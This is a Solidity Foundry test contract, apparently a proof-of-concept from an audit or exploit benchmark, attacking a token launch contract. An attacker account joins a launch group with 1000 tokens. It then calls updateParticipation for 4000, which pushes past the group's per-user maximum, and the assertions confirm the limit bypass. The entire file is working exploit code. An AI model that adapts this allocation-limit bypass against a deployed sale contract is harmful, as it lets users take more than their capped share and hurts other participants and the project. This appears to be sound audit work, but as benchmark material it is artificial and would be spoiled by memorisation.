// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L01_r1 is ExhibitHarness {
    address internal attacker;
    bytes32 internal attackGroupId;
    bytes32 internal attackUserId;
    bytes32 internal initialParticipationId;
    bytes32 internal newParticipationId;

    function exploit() internal override {
        attacker = address(0xBEEF);
        attackGroupId = keccak256("attackGroup");
        attackUserId = keccak256("attackerUser");
        initialParticipationId = keccak256("initialParticipation");
        newParticipationId = keccak256("newParticipation");

        _attacker(attacker);
        _impact("token_decimals", 18);

        _fundAttacker();
        _createAttackGroup();
        _participateInitial();
        _updateToExcess();

        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(attackGroupId);
        ParticipationInfo memory info = launch.getParticipationInfo(newParticipationId);

        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max token allocation bypass failed");
        assertEq(
            launch.getUserTokensByLaunchGroup(attackGroupId, attackUserId),
            1300 * 10 ** launch.tokenDecimals(),
            "user token accounting mismatch"
        );
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 1000 * 10 ** launch.tokenDecimals());
    }

    function _createAttackGroup() private {
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true});

        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(attackGroupId, address(currency), currencyConfig, settings);
    }

    function _participateInitial() private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: attackGroupId,
            launchParticipationId: initialParticipationId,
            userId: attackUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function _updateToExcess() private {
        UpdateParticipationRequest memory request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: attackGroupId,
            prevLaunchParticipationId: initialParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: attackUserId,
            userAddress: attacker,
            tokenAmount: 4000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.prank(attacker);
        launch.updateParticipation(request, signature);
    }
}
